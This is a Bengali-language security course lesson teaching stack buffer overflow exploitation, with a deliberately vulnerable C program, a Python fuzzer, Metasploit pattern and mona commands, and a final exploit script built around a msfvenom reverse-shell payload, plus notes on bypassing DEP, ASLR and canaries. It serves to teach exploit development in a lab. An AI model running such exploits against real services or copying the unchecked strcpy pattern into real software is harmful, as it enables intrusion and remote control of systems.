# ক্লাস ৩০: Buffer Overflow — বেসিক থেকে Exploitation 💥

## 📌 এই ক্লাসে যা শিখবেন

- Memory layout ও Stack
- Buffer Overflow কী ও কিভাবে হয়
- Stack-based Buffer Overflow exploit ধাপে ধাপে
- DEP, ASLR ও Protection bypass

---

## ১. Memory Layout

```
High Address
┌──────────────────────┐
│     Stack            │ ← Local variables, return address
│     ↓ grows down     │
├──────────────────────┤
│     Heap             │ ← Dynamic allocation (malloc)
│     ↑ grows up       │
├──────────────────────┤
│     BSS              │ ← Uninitialized global variables
├──────────────────────┤
│     Data             │ ← Initialized global variables
├──────────────────────┤
│     Text (Code)      │ ← Program instructions
└──────────────────────┘
Low Address
```

---

## ২. Stack Frame

```
Stack (function call):
┌──────────────────────┐
│     Parameters       │ ← ফাংশন আর্গুমেন্ট
├──────────────────────┤
│     Return Address   │ ← ফাংশন শেষে কোথায় যাবে (EIP)
├──────────────────────┤
│     Saved EBP        │ ← আগের Base Pointer
├──────────────────────┤
│     Local Variables  │ ← Buffer, variables
│     (Buffer)         │ ← 🎯 এখানে overflow!
└──────────────────────┘
```

---

## ৩. Vulnerable Code

```c
// ❌ দুর্বল কোড
#include <stdio.h>
#include <string.h>

void vulnerable(char *input) {
    char buffer[64];           // ৬৪ বাইট buffer
    strcpy(buffer, input);     // কোনো bounds check নেই!
}

int main(int argc, char *argv[]) {
    vulnerable(argv[1]);
    return 0;
}

// যদি input > 64 bytes হয়:
// buffer overflow → EIP overwrite → attacker code execution!
```

---

## ৪. Stack BOF Exploit পদক্ষেপ

### Step 1: Fuzzing — ক্র্যাশ পয়েন্ট খোঁজা

```python
import socket

buffer = b"A" * 100
while True:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect(("target", 9999))
        s.send(buffer)
        s.close()
        buffer += b"A" * 100
        print(f"Sent {len(buffer)} bytes")
    except:
        print(f"Crashed at {len(buffer)} bytes")
        break
```

### Step 2: EIP Offset — সঠিক offset খোঁজা

```bash
# Pattern create
msf-pattern_create -l 600 > pattern.txt

# Pattern offset (EIP value থেকে)
msf-pattern_offset -l 600 -q 39694438
# Offset: 524
```

### Step 3: EIP কন্ট্রোল verify

```python
offset = 524
eip = b"BBBB"      # 42424242 EIP তে দেখাবে
buffer = b"A" * offset + eip + b"C" * 200
```

### Step 4: Bad Characters চিহ্নিত করা

```python
# সব বাইট পাঠান, কোনটি shellcode ভেঙে দেয় দেখুন
badchars = (b"\x01\x02\x03...\xff")  # \x00 সবসময় bad
# Debugger এ memory দেখে missing/corrupted bytes চিহ্নিত করুন
```

### Step 5: JMP ESP ঠিকানা খোঁজা

```bash
# Immunity Debugger + mona.py
!mona modules              # Unprotected modules
!mona find -s "\xff\xe4" -m module.dll    # JMP ESP
```

### Step 6: Shellcode ও Final Exploit

```python
import socket, struct

offset = 524
jmp_esp = struct.pack("<I", 0x625011af)  # JMP ESP address
nop_sled = b"\x90" * 16

# msfvenom -p windows/shell_reverse_tcp LHOST=IP LPORT=4444 -b "\x00" -f python
shellcode = b"\xdb\xc0\x31..."

buffer = b"A" * offset + jmp_esp + nop_sled + shellcode

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("target", 9999))
s.send(buffer)
s.close()
```

---

## ৫. সুরক্ষা ব্যবস্থা

```
├── DEP (Data Execution Prevention) → Stack এ কোড execute বন্ধ
├── ASLR (Address Space Layout Randomization) → ঠিকানা র‍্যান্ডম
├── Stack Canaries → Buffer ও EIP এর মাঝে guard value
├── PIE (Position Independent Executable)
└── SafeSEH → SEH handler validation

Bypass:
├── DEP bypass → ROP (Return Oriented Programming)
├── ASLR bypass → Information leak, brute force
├── Canary bypass → Format string, information leak
└── SEH exploit → SEH overwrite (Windows)
```

---

## ✅ চেকলিস্ট

- [ ] Memory layout ও Stack বুঝি
- [ ] Buffer Overflow কনসেপ্ট বুঝি
- [ ] Fuzzing ও EIP offset খুঁজতে পারি
- [ ] Bad characters চিহ্নিত করতে পারি
- [ ] Basic BOF exploit লিখতে পারি

---

[⬅️ আগের ক্লাস](class-29.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ৩১ — Exploit Development](class-31.md)
